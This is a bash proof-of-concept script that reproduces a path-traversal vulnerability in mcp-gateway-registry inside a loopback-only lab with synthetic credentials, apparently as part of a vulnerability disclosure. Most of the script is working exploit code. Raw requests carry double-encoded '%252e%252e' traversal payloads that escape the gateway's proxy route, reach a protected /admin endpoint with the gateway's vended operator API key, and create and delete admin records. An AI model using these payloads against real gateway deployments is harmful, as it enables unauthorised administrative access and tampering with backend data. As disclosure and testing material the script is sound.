#!/usr/bin/env bash
# One-command local proof for MCPGW-GP-01 (v0.3.1 — real credential vending,
# stateful backend, credential-privilege ladder).
# Lab-only: binds 127.0.0.1 only and never contacts a remote target.
set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
if [ -z "${REPO_DIR:-}" ]; then
  REPO_DIR=""
  for candidate in \
    "$(cd "$SCRIPT_DIR/../.." && pwd)/mcp-gateway-registry" \
    "$(cd "$SCRIPT_DIR/../../.." 2>/dev/null && pwd)/mcp-gateway-registry"; do
    if [ -f "$candidate/auth_server/server.py" ]; then
      REPO_DIR="$candidate"
      break
    fi
  done
  REPO_DIR="${REPO_DIR:-$(cd "$SCRIPT_DIR/../.." && pwd)/mcp-gateway-registry}"
fi
WORKDIR="${WORKDIR:-/tmp/mcp-gateway-registry-proof}"
TARGET_URL="${TARGET_URL:-https://github.com/agentic-community/mcp-gateway-registry.git}"
TESTED_COMMIT="${TESTED_COMMIT:-426369ac0e3ac118181a105ae951700a4f590005}"
FRONT_PORT="${FRONT_PORT:-18080}"
HOP_PORT="${HOP_PORT:-18081}"
BACKEND_PORT="${BACKEND_PORT:-18082}"
APP_PORT="${APP_PORT:-18084}"
VEND_PORT="${VEND_PORT:-18083}"
# BACKEND_IMPL=nginx (default): TLS nginx normalizes, proxies to stateful app.
# BACKEND_IMPL=python: stateful app terminates TLS itself and normalizes —
# a second, independent backend implementation for the same proof.
BACKEND_IMPL="${BACKEND_IMPL:-nginx}"
NGINX_BIN="${NGINX_BIN:-}"
PYTHON_BIN="${PYTHON_BIN:-python3}"

# Shared lab secrets (synthetic; never real credentials).
export SECRET_KEY="${SECRET_KEY:-local-proof-secret-key-0123456789abcdef}"
export AUTH_SERVER_NGINX_MARKER_SECRET="${AUTH_SERVER_NGINX_MARKER_SECRET:-local-marker-secret-0123456789abcdef}"
# Admit the loopback lab backend through the REAL SSRF allowlist path
# (SSRF_ALLOWED_CIDRS), exactly as an operator would for an in-cluster target.
export SSRF_ALLOWED_CIDRS="${SSRF_ALLOWED_CIDRS:-127.0.0.0/8}"
export GENERIC_PROXY_TOKEN_TTL_SECONDS="${GENERIC_PROXY_TOKEN_TTL_SECONDS:-600}"
export PYTHONPATH="$REPO_DIR${PYTHONPATH:+:$PYTHONPATH}"

mkdir -p "$WORKDIR"

# 1. Target checkout: use the sibling checkout or clone the tested commit.
if [ ! -f "$REPO_DIR/auth_server/server.py" ]; then
  if [ "${AUTO_CLONE:-1}" = "1" ] && command -v git >/dev/null 2>&1; then
    echo "[*] Target checkout missing at $REPO_DIR; cloning into $WORKDIR/target-repo" >&2
    REPO_DIR="$WORKDIR/target-repo"
    if [ ! -d "$REPO_DIR/.git" ]; then
      git clone --quiet "$TARGET_URL" "$REPO_DIR"
    fi
    git -C "$REPO_DIR" checkout --quiet --detach "$TESTED_COMMIT"
  else
    echo "ERROR: target checkout not found at $REPO_DIR" >&2
    echo "Clone https://github.com/agentic-community/mcp-gateway-registry and checkout $TESTED_COMMIT," >&2
    echo "or set REPO_DIR=/path/to/mcp-gateway-registry." >&2
    exit 1
  fi
fi
ACTUAL_COMMIT="unknown"
if command -v git >/dev/null 2>&1 && git -C "$REPO_DIR" rev-parse --git-dir >/dev/null 2>&1; then
  ACTUAL_COMMIT="$(git -C "$REPO_DIR" rev-parse HEAD 2>/dev/null || echo unknown)"
fi
echo "[i] Target: $REPO_DIR (HEAD $ACTUAL_COMMIT)" >&2
if [ "$ACTUAL_COMMIT" != "$TESTED_COMMIT" ]; then
  echo "[!] Note: tested commit is $TESTED_COMMIT; current checkout is $ACTUAL_COMMIT." >&2
fi

# 2. Python packages: use the current interpreter if ready, otherwise create a local venv.
if [ "${FORCE_LOCAL_VENV:-0}" != "1" ] && "$PYTHON_BIN" -c 'import fastapi, uvicorn, httpx, pydantic, pydantic_settings, jwt, cryptography' >/dev/null 2>&1; then
  :
else
  if [ ! -x "$WORKDIR/venv/bin/python" ]; then
    echo "[*] Installing Python dependencies in $WORKDIR/venv" >&2
    if command -v uv >/dev/null 2>&1; then
      uv venv --quiet --python 3.12 "$WORKDIR/venv"
      uv pip install --quiet --python "$WORKDIR/venv/bin/python" -r "$SCRIPT_DIR/requirements.txt"
    elif "$PYTHON_BIN" -m venv "$WORKDIR/venv" >/dev/null 2>&1; then
      "$WORKDIR/venv/bin/python" -m pip install --quiet -r "$SCRIPT_DIR/requirements.txt"
    else
      echo "ERROR: Python packages are missing and no local venv could be created." >&2
      echo "Install requirements from $SCRIPT_DIR/requirements.txt." >&2
      exit 1
    fi
  fi
  PYTHON_BIN="$WORKDIR/venv/bin/python"
fi
export PYTHONPATH="$REPO_DIR"

# 3. Check the loopback ports before starting anything.
CHECK_PORTS=("$FRONT_PORT" "$HOP_PORT" "$BACKEND_PORT" "$VEND_PORT")
if [ "$BACKEND_IMPL" = "nginx" ]; then
  CHECK_PORTS+=("$APP_PORT")
fi
if ! "$PYTHON_BIN" - "${CHECK_PORTS[@]}" <<'PY'
import socket, sys
ports = [int(x) for x in sys.argv[1:]]
if len(set(ports)) != len(ports):
    print(f"ERROR: ports must be different: {ports}", file=sys.stderr)
    sys.exit(1)
for port in ports:
    sock = socket.socket()
    sock.settimeout(0.2)
    try:
        if sock.connect_ex(("127.0.0.1", port)) == 0:
            print(f"ERROR: 127.0.0.1:{port} is already in use. Stop that process or set the *_PORT vars.", file=sys.stderr)
            sys.exit(1)
    finally:
        sock.close()
PY
then
  exit 1
fi

UPSTREAM_URL="https://127.0.0.1:$BACKEND_PORT/v1?fixed=operator"

# 4. Build the harness once (it emits mint_tokens.py), mint REAL generic-proxy
#    tokens (one per method, as /validate does), then rebuild so front.conf
#    embeds them.
"$PYTHON_BIN" "$SCRIPT_DIR/make_harness.py" \
  --repo "$REPO_DIR" --workdir "$WORKDIR" \
  --front-port "$FRONT_PORT" --hop-port "$HOP_PORT" \
  --backend-port "$BACKEND_PORT" --app-port "$APP_PORT" \
  --vend-port "$VEND_PORT" >/dev/null
"$PYTHON_BIN" "$WORKDIR/mint_tokens.py" "$REPO_DIR" "$WORKDIR/tokens.json" "$UPSTREAM_URL"
"$PYTHON_BIN" "$SCRIPT_DIR/make_harness.py" \
  --repo "$REPO_DIR" --workdir "$WORKDIR" \
  --front-port "$FRONT_PORT" --hop-port "$HOP_PORT" \
  --backend-port "$BACKEND_PORT" --app-port "$APP_PORT" \
  --vend-port "$VEND_PORT" \
  --tokens-file "$WORKDIR/tokens.json" >/dev/null

# 6. Self-signed lab cert for the TLS backend.
if [ ! -f "$WORKDIR/backend-cert.pem" ]; then
  openssl req -x509 -newkey rsa:2048 -keyout "$WORKDIR/backend-key.pem" \
    -out "$WORKDIR/backend-cert.pem" -days 2 -nodes -subj "/CN=127.0.0.1" >/dev/null 2>&1
fi

# 7. nginx: use system nginx, a cached copy, or download the Ubuntu package locally.
if [ -z "$NGINX_BIN" ]; then
  if command -v nginx >/dev/null 2>&1; then
    NGINX_BIN="$(command -v nginx)"
  elif [ -x "$WORKDIR/nginxroot/usr/sbin/nginx" ]; then
    NGINX_BIN="$WORKDIR/nginxroot/usr/sbin/nginx"
  else
    if ! command -v apt-get >/dev/null 2>&1 || ! command -v dpkg-deb >/dev/null 2>&1; then
      echo "ERROR: nginx is missing and apt-get/dpkg-deb are not available." >&2
      echo "Set NGINX_BIN=/path/to/nginx and rerun." >&2
      exit 1
    fi
    echo "[*] nginx missing; downloading Ubuntu package locally (no root)" >&2
    mkdir -p "$WORKDIR/nginx-download" "$WORKDIR/nginxroot"
    rm -f "$WORKDIR/nginx-download"/nginx*.deb
    (cd "$WORKDIR/nginx-download" && apt-get download nginx >/dev/null 2>&1 && dpkg-deb -x nginx*.deb "$WORKDIR/nginxroot")
    NGINX_BIN="$WORKDIR/nginxroot/usr/sbin/nginx"
  fi
fi
"$NGINX_BIN" -v >/dev/null 2>&1 || { echo "ERROR: nginx binary failed: $NGINX_BIN" >&2; exit 1; }
echo "[i] nginx: $("$NGINX_BIN" -v 2>&1)" >&2

cd "$WORKDIR"
rm -f front-access.log front-error.log backend-access.log backend-error.log \
      backend-app.log hop.log vend.log hop-records.jsonl \
      front-nginx.pid backend-nginx.pid hop-stdout.log vend-stdout.log backend-stdout.log backend-app-stdout.log front-stdout.log proof-output.txt
FRONT_PID=""; BACKEND_PID=""; HOP_PID=""; VEND_PID=""; APP_PID=""
cleanup() {
  set +e
  for pid in "$FRONT_PID" "$BACKEND_PID" "$HOP_PID" "$VEND_PID" "$APP_PID"; do
    [ -n "$pid" ] || continue
    kill "$pid" 2>/dev/null || true
  done
  for pid in "$FRONT_PID" "$BACKEND_PID" "$HOP_PID" "$VEND_PID" "$APP_PID"; do
    [ -n "$pid" ] || continue
    wait "$pid" 2>/dev/null || true
  done
}
trap cleanup EXIT

# 8. Start the registry vend service, the auth hop, and both nginx instances.
"$PYTHON_BIN" vend_app.py > vend-stdout.log 2>&1 &
VEND_PID=$!
"$PYTHON_BIN" hop_app.py > hop-stdout.log 2>&1 &
HOP_PID=$!
if [ "$BACKEND_IMPL" = "python" ]; then
  "$PYTHON_BIN" backend_app.py "$BACKEND_PORT" --tls "$WORKDIR/backend-cert.pem" "$WORKDIR/backend-key.pem" --workdir "$WORKDIR" > backend-app-stdout.log 2>&1 &
else
  "$PYTHON_BIN" backend_app.py "$APP_PORT" --workdir "$WORKDIR" > backend-app-stdout.log 2>&1 &
fi
APP_PID=$!
for _ in $(seq 1 100); do
  curl -fsS "http://127.0.0.1:$HOP_PORT/proof/last" >/dev/null 2>&1 \
    && curl -fsS "http://127.0.0.1:$VEND_PORT/proof/entity" >/dev/null 2>&1 && break
  sleep 0.2
done
if ! kill -0 "$HOP_PID" 2>/dev/null || ! kill -0 "$VEND_PID" 2>/dev/null || ! kill -0 "$APP_PID" 2>/dev/null; then
  echo "ERROR: local services failed to start:" >&2
  echo "--- vend-stdout ---" >&2; cat vend-stdout.log >&2
  echo "--- hop-stdout ---" >&2; cat hop-stdout.log >&2
  echo "--- backend-app-stdout ---" >&2; cat backend-app-stdout.log >&2
  exit 1
fi
if [ "$BACKEND_IMPL" = "nginx" ]; then
  "$NGINX_BIN" -p "$WORKDIR" -c "$WORKDIR/backend.conf" -e "$WORKDIR/backend-error.log" -g 'daemon off;' > backend-stdout.log 2>&1 &
  BACKEND_PID=$!
fi
"$NGINX_BIN" -p "$WORKDIR" -c "$WORKDIR/front.conf" -e "$WORKDIR/front-error.log" -g 'daemon off;' > front-stdout.log 2>&1 &
FRONT_PID=$!
sleep 0.4
for pid in "$BACKEND_PID" "$FRONT_PID" "$APP_PID"; do
  [ -n "$pid" ] || continue
  if ! kill -0 "$pid" 2>/dev/null; then
    echo "ERROR: a backend service failed to start" >&2
    cat backend-stdout.log front-stdout.log backend-app-stdout.log 2>/dev/null >&2
    exit 1
  fi
done

# 9. Send raw requests (no client-side path normalization).
"$PYTHON_BIN" - "$FRONT_PORT" <<'PY' > proof-output.txt
import socket, sys
FRONT_PORT = int(sys.argv[1])

def raw_request(method, path, body=b""):
    sock = socket.create_connection(('127.0.0.1', FRONT_PORT), timeout=5)
    req = (
        f"{method} {path} HTTP/1.1\r\n"
        "Host: gateway.local\r\n"
        "Authorization: Bearer USER-GATEWAY-TOKEN\r\n"
        "Content-Type: application/json\r\n"
        f"Content-Length: {len(body)}\r\n"
        "Connection: close\r\n\r\n"
    ).encode('ascii') + body
    sock.sendall(req)
    data = b''
    while True:
        chunk = sock.recv(65536)
        if not chunk:
            break
        data += chunk
    sock.close()
    return data.decode('utf-8', 'replace')

cases = [
    ('baseline',              'GET',    '/gateway/skill/proxy-demo/reports', b''),
    ('baseline-query',        'GET',    '/gateway/skill/proxy-demo/reports?probe=caller-item', b''),
    ('literal-dot',           'GET',    '/gateway/skill/proxy-demo/../admin', b''),
    ('single-encoded',        'GET',    '/gateway/skill/proxy-demo/%2e%2e/admin', b''),
    ('double-encoded',        'GET',    '/gateway/skill/proxy-demo/%252e%252e/admin', b''),
    ('mixed-double',          'GET',    '/gateway/skill/proxy-demo/%252E%252E/admin', b''),
    ('triple-encoded',        'GET',    '/gateway/skill/proxy-demo/%25252e%25252e/admin', b''),
    ('encoded-slash',         'GET',    '/gateway/skill/proxy-demo/%252e%252e%252fadmin', b''),
    ('backslash',             'GET',    '/gateway/skill/proxy-demo/%252e%252e%255cadmin', b''),
    ('multi-traversal',       'GET',    '/gateway/skill/proxy-demo/%252e%252e%252f%252e%252e%252fadmin', b''),
    # Stateful integrity demonstration: read state, write via traversal,
    # read again to prove the modification persisted, delete via traversal,
    # read again to prove removal.
    ('state-read-before',     'GET',    '/gateway/skill/proxy-demo/%252e%252e/admin/items', b''),
    ('post-traversal',        'POST',   '/gateway/skill/proxy-demo/%252e%252e/admin/items', b'{"id":"PWN-001","role":"admin"}'),
    ('state-read-after-post', 'GET',    '/gateway/skill/proxy-demo/%252e%252e/admin/items', b''),
    ('delete-traversal',      'DELETE', '/gateway/skill/proxy-demo/%252e%252e/admin/items/PWN-001', b''),
    ('state-read-after-del',  'GET',    '/gateway/skill/proxy-demo/%252e%252e/admin/items', b''),
    ('post-baseline',         'POST',   '/gateway/skill/proxy-demo/reports', b'{"synthetic":true}'),
    # Credential-privilege ladder: the same traversal inherits whatever
    # privilege the entity's STORED credential carries.
    ('ro-read-traversal',     'GET',    '/gateway/skill/proxy-demo-ro/%252e%252e/admin', b''),
    ('ro-write-traversal',    'POST',   '/gateway/skill/proxy-demo-ro/%252e%252e/admin/items', b'{"id":"PWN-RO","role":"admin"}'),
    ('open-read-traversal',   'GET',    '/gateway/skill/proxy-demo-open/%252e%252e/admin', b''),
]
for name, method, path, body in cases:
    print('=' * 70)
    print(f'CASE {name}: {method} {path}')
    resp = raw_request(method, path, body)
    print('\n'.join(resp.splitlines()[:25]))
PY
{
  echo '===== VEND ENTITY FIXTURE ====='
  curl -fsS "http://127.0.0.1:$VEND_PORT/proof/entity" 2>/dev/null || true
  echo
  echo '===== HOP RECORDS ====='
  cat hop-records.jsonl 2>/dev/null || true
  echo '===== VEND STDOUT ====='
  cat vend-stdout.log 2>/dev/null || true
  echo '===== BACKEND ACCESS LOG ====='
  cat backend-access.log 2>/dev/null || true
  echo '===== BACKEND APP LOG ====='
  cat backend-app.log 2>/dev/null || true
  echo '===== FRONT ACCESS LOG ====='
  cat front-access.log 2>/dev/null || true
  echo '===== HOP STDOUT ====='
  cat hop-stdout.log 2>/dev/null || true
  echo '===== VEND STDOUT ====='
  cat vend-stdout.log 2>/dev/null || true
} >> proof-output.txt

cat proof-output.txt

# 10. Check the expected result automatically.
"$PYTHON_BIN" - "$WORKDIR" "$BACKEND_PORT" <<'PY'
import http.client
import json
import pathlib
import ssl
import sys

work = pathlib.Path(sys.argv[1])
backend_port = int(sys.argv[2])
out = (work / "proof-output.txt").read_text()
records = []
for line in (work / "hop-records.jsonl").read_text().splitlines():
    if line.strip():
        records.append(json.loads(line))
front_log = (work / "front-access.log").read_text()
backend_log = ""
for name in ("backend-access.log", "backend-app.log"):
    p = work / name
    if p.exists():
        backend_log += p.read_text()
vend_log = (work / "vend-stdout.log").read_text() if (work / "vend-stdout.log").exists() else ""

APIKEY = "OPERATOR-API-KEY-7f3d-synthetic"
ROKEY = "READONLY-API-KEY-7f3d-synthetic"
EXPECTED_KEY = {
    "skills/proxy-demo": APIKEY,
    "skills/proxy-demo-ro": ROKEY,
    "skills/proxy-demo-open": None,
}


def front_status(path, code):
    return any(f'"GET {path} HTTP/1.1" {code} ' in line for line in front_log.splitlines())


# Control: hit the backend /admin directly WITHOUT the operator credential.
# It must 403, proving the resource is genuinely protected and the gateway
# traversal (not an open endpoint) is what exposes it.
ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
control_status = None
try:
    conn = http.client.HTTPSConnection("127.0.0.1", backend_port, context=ctx, timeout=5)
    conn.request("GET", "/admin")
    control_status = conn.getresponse().status
    conn.close()
except Exception as exc:
    print(f"[!] control request failed: {exc}", file=sys.stderr)

# Every record that reached the backend must carry exactly the credential the
# real vend returned for ITS entity (admin key / read-only key / none).
reached = [r for r in records if r.get("backend_status")]
cred_ok = bool(reached) and all(
    r.get("forwarded_headers", {}).get("x-api-key")
    == EXPECTED_KEY.get(r.get("bound_path"))
    for r in reached
)


def entity_records(slug, method=None):
    out = [r for r in records if r.get("bound_path") == f"skills/{slug}"]
    if method:
        out = [r for r in out if r.get("method") == method]
    return out

checks = {
    "baseline reaches /v1": "V1_REACHED uri=/v1/reports" in out,
    "baseline-query reaches /v1 with caller item": "V1_REACHED uri=/v1/reports" in out and "probe=caller-item" in out,
    "literal dot rejected at front": front_status("/gateway/skill/proxy-demo/../admin", 404),
    "single-encoded dot rejected at front": front_status("/gateway/skill/proxy-demo/%2e%2e/admin", 404),
    "double-encoded GET reaches protected /admin (synthetic data)": "synthetic_admin_records" in out,
    "mixed-case double reaches /admin": out.count("synthetic_admin_records") >= 2,
    "triple-encoded does not escape": "V1_REACHED uri=/v1/%2e%2e/admin" in out,
    "POST traversal writes state (state_changed)": '"synthetic_admin_write": "state_changed"' in out or '"synthetic_admin_write":"state_changed"' in out,
    "DELETE traversal removes state": "no_such_item" not in out and out.count("state_changed") >= 2,
    "real vend returned the stored X-API-Key": "generic upstream-headers vended" in vend_log,
    "vended credential forwarded on every backend hit": cred_ok,
    "backend log shows /admin with operator api key": "/admin" in backend_log and APIKEY in backend_log,
    "control: /admin without credential is 403": control_status == 403,
}

# Structural state verification: the three GET /admin/items hop records carry
# the backend bodies in order — confirm PWN-001 is absent before the POST,
# present after it, and gone after the DELETE. An actual persisted state
# change, not just a 200 on a write route.
state_reads = [
    r for r in records
    if r.get("method") == "GET" and r.get("raw_path", "").endswith("/admin/items")
]
state_ok = False
try:
    if len(state_reads) >= 3:
        bodies = [json.loads(r["backend_body"]) for r in state_reads[-3:]]
        ids = [{i.get("id") for i in b.get("items", [])} for b in bodies]
        state_ok = ("PWN-001" not in ids[0] and "PWN-001" in ids[1]
                    and "PWN-001" not in ids[2])
except Exception:
    state_ok = False
checks["state read-after-delete lacks PWN-001"] = state_ok
# Credential-privilege ladder: identical traversal, different stored cred.
checks["ro entity: traversal GET /admin succeeds with read-only key"] = any(
    r.get("backend_status") == 200 and "synthetic_admin_records" in r.get("backend_body", "")
    for r in entity_records("proxy-demo-ro", "GET"))
checks["ro entity: traversal POST /admin/items denied (403) by backend policy"] = any(
    r.get("backend_status") == 403 for r in entity_records("proxy-demo-ro", "POST"))
checks["open entity: traversal GET /admin denied (403), no credential vended"] = any(
    r.get("backend_status") == 403
    and "x-api-key" not in r.get("forwarded_headers", {})
    for r in entity_records("proxy-demo-open", "GET"))
failed = [name for name, ok in checks.items() if not ok]
if failed:
    print("[-] PROOF FAILED: " + "; ".join(failed), file=sys.stderr)
    sys.exit(1)
print(f"[+] PROOF OK: {len(reached)} request(s) reached the backend; "
      f"escaped requests carried the REAL vended operator credential {APIKEY}.")
print(f"[+] Control: direct /admin without credential -> HTTP {control_status}.")
print(f"[+] Output saved in {work}")
PY
